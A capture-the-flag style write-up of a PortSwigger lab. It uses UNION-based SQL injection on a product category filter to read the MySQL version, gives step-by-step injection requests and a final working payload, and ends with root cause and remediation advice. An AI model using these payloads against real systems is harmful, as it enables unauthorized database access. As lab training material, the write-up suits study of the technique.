# \# Lab 01: SQL Injection — Querying Database Type and Version (MySQL/Microsoft)

# 

# \*\*Lab link:\*\* https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft

# \*\*Difficulty:\*\* Practitioner

# \*\*Status:\*\* ✅ Solved

# 

# \## Objective

# Make the database retrieve the string: '8.0.42-0ubuntu0.20.04.1'

# 

# \## Vulnerable Parameter

# category parameter in the GET /filter?category=<value> request, used to filter products on the "WE LIKE TO SHOP" e-commerce page.

# 

# \## Methodology

# 

# \### Step 1 — Confirm injection point

# Sent: GET /filter?category=Accessories' HTTP/1.1

# Result: 500 Internal Server Error — confirms the single quote broke the SQL query, indicating the parameter is not sanitized.

# 

# \### Step 2 — Determine number of columns (ORDER BY)

# Tested incrementally:

# \- GET /filter?category=Accessories'%20ORDER%20BY%201--%20- → 200 OK

# \- GET /filter?category=Accessories'%20ORDER%20BY%202--%20- → 200 OK

# \- GET /filter?category=Accessories'%20ORDER%20BY%203--%20- → 500 Internal Server Error

# 

# Conclusion: The query returns exactly 2 columns.### Step 3 — Confirm UNION SELECT compatibility

Sent: GET /filter?category=Accessories'%20UNION%20SELECT%20NULL,NULL--%20-

Result: 200 OK, new empty row appeared in the product table — confirms 2-column UNION injection works.



\### Step 4 — Identify which columns are reflected in output

Sent: GET /filter?category=Accessories'%20UNION%20SELECT%20'a','b'--%20-

Result: New row rendered with "a" in the title position and "b" in the description position. Both columns are reflected in the page output (column 1 → product title, column 2 → product description).



\### Step 5 — Extract database version

Sent: GET /filter?category=Accessories'%20UNION%20SELECT%20@@version,NULL--%20-

Result: 200 OK, response contained: 8.0.42-0ubuntu0.20.04.1

This matches the exact target string required by the lab.



\## Final Payload

category=Accessories' UNION SELECT @@version,NULL-- -



\## Confirmation

Lab status changed to "Solved" — screenshot: screenshots/01\_sqli\_1\_solved.png



\## Root Cause

User-controlled input in the category parameter is concatenated directly into a SQL query without sanitization or parameterization, allowing arbitrary SQL execution via UNION-based injection.



\## Remediation

\- Use parameterized queries / prepared statements instead of string concatenation.

\- Apply strict allow-list validation on the category parameter (e.g., only permit predefined category names).

\- Disable detailed database error messages in production (the 500 error leaked query structure information).

